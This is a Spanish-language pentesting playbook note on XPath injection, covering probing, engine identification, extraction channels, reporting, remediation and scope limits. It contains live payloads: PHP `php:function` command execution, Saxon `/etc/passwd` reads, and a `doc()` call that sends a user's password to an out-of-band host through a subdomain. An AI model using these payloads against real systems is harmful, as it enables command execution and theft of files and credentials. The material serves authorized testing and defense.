---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Explotacion
  - Tipo/Playbook
Descripción: "El procedimiento de principio a fin: identificar el motor antes que nada, elegir el canal de extracción y saber cuándo el techo es RCE o solo lectura"
Fecha de actualización: 2026-12-29
Nota previa: "[[09 - Detección y telemetría de XPath Injection]]"
Nota siguiente: ""
Area: "[[XPath Injection.base|XPath Injection]]"
---

Las notas anteriores explican cada técnica. Esta es la capa que falta: <mark style="background: #ADCCFFA6;">qué hacer, en qué orden, y qué rama tomar según lo que responde el objetivo</mark>. Para tenerla abierta durante un engagement.

La regla que lo gobierna todo, y que es específica de XPath: <mark style="background: #FF5582A6;">**identifica el motor antes de elegir el payload**</mark>. La mitad de los `payloads` que circulan son de XPath 2.0 y no existen en PHP, lxml, Java ni .NET. Sin ese paso, pasas horas peleando con un filtro inexistente.

# El flujo

```mermaid
flowchart TD
    A["Parámetro que huele<br>a backend XML"] --> B["1 · Sondeo: ' luego ''"]
    B --> C{"¿Qué responde?"}
    C -->|"Error del parser"| D["2 · El error NOMBRA el motor"]
    C -->|"Nada cambia"| Z1["Probar otros parámetros<br>incl. el de campo de salida"]
    C -->|"Cambia sin error"| E["Oráculo booleano:<br>' or '1'='1  vs  '1'='2"]
    D --> F{"¿Qué motor?"}
    F -->|"Saxon"| G["Techo ALTO<br>doc() · unparsed-text()"]
    F -->|"PHP"| H{"¿registerPhpFunctions?"}
    F -->|"lxml / Java / .NET"| I["XPath 1.0<br>solo extracción"]
    H -->|"sí"| J["Techo MÁXIMO<br>php:function → RCE"]
    H -->|"no / desconocido"| I
    E --> K["3 · Contexto de inyección"]
    D --> K
    K --> L{"¿Controlas el campo<br>de SALIDA?"}
    L -->|"Sí"| M["4a · Volcado directo<br>f = x | //text()"]
    L -->|"No"| N{"¿Se refleja algún dato?"}
    N -->|"Sí"| O["4b · Schema walking<br>name() · count() · substring()"]
    N -->|"No"| P["4c · Ciega con oráculo<br>substring-before + binaria"]
    G --> Q["5 · OOB: doc() con el dato<br>en el subdominio"]
    J --> R["5 · RCE: confirmar con id,<br>parar ahí"]
    M --> S["6 · Reporte"]
    O --> S
    P --> S
    Q --> S
    R --> S
```

# 1 · Sondeo, en tres peticiones

```text
'        → ¿error de parser?
''       → ¿vuelve a la normalidad?   ← esto descarta el falso positivo
' or '   → ¿cambia el resultado?
```

<mark style="background: #8000E1A6;">El paso 2 es el que la gente se salta y el que decide</mark>: un `500` ante una comilla puede ser cualquier cosa; un `500` que **desaparece** al enviar dos comillas es una inyección confirmada. Y si el campo es numérico, el sondeo es otro: `1 or 1=1` frente a `1 or 1=2`.

Si nada cambia en el campo obvio, prueba el **parámetro de campo de salida** (`sort=`, `field=`, `f=`, `orderby=`, `format=`) antes de abandonar: es la superficie que casi nadie mapea y la más explotable.

# 2 · Identificar el motor — el paso que fija el techo

## Señales

| Firma en el error | Motor | Techo |
| - | - | - |
| `DOMXPath::query()` · `SimpleXMLElement::xpath()` | PHP | Extracción · <mark style="background: #FF5582A6;">RCE si hay `registerPhpFunctions`</mark> |
| `XPathEvalError` | lxml | Extracción + regex `re:test` |
| `javax.xml.xpath.XPathExpressionException` | Java JDK | Extracción |
| `net.sf.saxon.trans.XPathException` | <mark style="background: #FFB86CA6;">Saxon</mark> | <mark style="background: #FFB86CA6;">SSRF + lectura de ficheros</mark> |
| `System.Xml.XPath.XPathException` | .NET | Extracción |
| `Nokogiri::XML::XPath::SyntaxError` | Ruby | Extracción |
| `misquoted literal... expected double quote` | libxml2 | <mark style="background: #8000E1A6;">Te dice qué comilla cerrar</mark> |

Sin error visible: prueba una función que solo existe en 2.0+ y mira si cambia algo.

```text
' or string-length(unparsed-text('/etc/passwd'))>0 or '
→ si no pasa nada, asume 1.0 y deja de buscar doc()/unparsed-text()
```

# 3 · Fijar el contexto

| Contexto | Pinta de | Romper con | Reparar con |
| - | - | - | - |
| Literal en predicado | `[x='IN']` | `'` | `' or '1'='1` |
| Dentro de función | `[contains(d,'IN')]` | `')` | `') or ('1'='1` |
| Numérico | `[position()=IN]` | nada | `1 or 1=1` |
| <mark style="background: #FFB8EBA6;">Ruta de nodo</mark> | `/a/b/IN` | — | `IN \| //text()` |

# 4 · Elegir el canal de extracción, de más barato a más caro

```text
4a. ¿Controlas el campo de salida?     → f = x | //text()        1 petición
4b. ¿Se refleja algún valor?           → name() + count()        ~10 peticiones
    ¿Se refleja un único valor?        → substring() paginado    ~10 peticiones
4c. ¿Solo hay un sí/no?                → oráculo + binaria       ~6 por carácter
4d. ¿Ni siquiera eso?                  → time-based              frágil y ruidoso
```

<mark style="background: #FF5582A6;">Agota 4a y 4b antes de tocar 4c</mark>. El error típico es saltar directo a la extracción ciega —porque es lo que automatiza la herramienta— cuando tres peticiones con `name()` y `count()` habrían dado el mapa entero.

Y en 4c, el primitivo correcto para XPath 1.0 (los operadores `<`/`>` comparan **números**, así que `substring(...)>'m'` es siempre falso):

```xpath
string-length(substring-before('_abcdefghijklmnopqrstuvwxyz0123456789',
                               substring(RUTA,POS,1))) > N
```

# 5 · Ramas de alto impacto

## PHP con `php:function` → RCE

```xpath
' or php:function('system','id') or '
```

<mark style="background: #FF5582A6;">Confirma con `id` y **para**</mark>. Es ejecución de comandos: en bug bounty, ir más allá de demostrarla suele estar explícitamente prohibido, y en un pentest requiere que el alcance lo cubra. Documenta el `payload`, la salida de `id`, y nada más.

## Saxon → SSRF y lectura de ficheros

```xpath
' or unparsed-text('/etc/passwd') or '
' or doc(concat('http://',//user[1]/password,'.TU-ID.oast.fun/')) or '
```

El segundo convierte la extracción ciega en instantánea: el dato viaja en el subdominio. Confirma el canal con un `doc('http://TU-ID.oast.fun/')` limpio antes de intentar exfiltrar nada.

## Nada funciona

```text
1. ¿Probaste el parámetro de campo de salida?
2. ¿Probaste contexto de función ( ') ) y numérico?
3. ¿El 'payload' que falla es de XPath 2.0 contra un motor 1.0?   ← lo más probable
4. ¿Hay allowlist? (rechaza todo carácter no alfanumérico por igual)
```

# 6 · Reporte

| Pieza | Por qué el triaje la pide |
| - | - |
| Petición cruda + respuesta, línea base y `payload` | Reproducibilidad |
| **El motor identificado** | Fija la severidad: lectura de XML vs RCE son dos informes distintos |
| La identidad obtenida, si hubo bypass | `' or '1'='1` entra como el **primer** usuario, no como admin |
| PoC mínima, no el volcado | `count(//user)` o `name(/*[1])` prueban el bug sin extraer datos de terceros |
| Corrección concreta | Variables XPath (lxml/Java/.NET), `DOMXPath::quote()` en PHP ≥8.4, allowlist cerrada para el campo de salida, y **quitar `registerPhpFunctions()`** |
| Ventana de actividad | El log de errores del cliente tendrá cada sondeo con comilla |

> [!danger]+ Los dos límites de alcance
> - <mark style="background: #FF5582A6;">`| //text()` sobre un fichero de usuarios extrae datos personales de terceros</mark>. Demuestra con `count()` o `name()` y para.
> - El `payload` temporal cuadrático consume CPU del servidor: contra producción, sin autorización explícita, es una DoS ([[09 - Detección y telemetría de XPath Injection|telemetría]]).

# Criterio de abandono

- Ningún metacarácter produce diferencia en **ningún** parámetro, incluido el de salida → allowlist o consulta parametrizada.
- Hay inyección pero ningún canal discrimina y el time-based no retrasa → reporta el vector como demostrado y la extracción como no viable.
- El `payload` que falla es de XPath 2.0 y el motor es 1.0 → no es un filtro; cambia de repertorio, no de ofuscación.
- El coste en peticiones supera el *rate limit* o la ventana del engagement → documenta el vector, no lo fuerces.

> [!info]+ Notas que sostienen cada paso
> [[00 - Introducción a XPath Injection|00 · sintaxis y versiones por stack]] · [[01 - Detección de XPath Injection|01 · firmas de motor y contexto]] · [[02 - Bypass de autenticación con XPath|02 · bypass e identidad]] · [[03 - Exfiltración de datos con XPath|03 · unión y campo de salida]] · [[04 - Exfiltración avanzada (schema walking)|04 · schema walking]] · [[05 - XPath ciega y basada en tiempo|05 · oráculo y binaria]] · [[06 - Evasión de filtros y WAF en XPath|06 · evasión y php:function]] · [[07 - Arsenal de herramientas XPath|07 · XCat y el script manual]] · [[08 - Prevención de XPath Injection|08 · corrección]] · [[09 - Detección y telemetría de XPath Injection|09 · telemetría]].
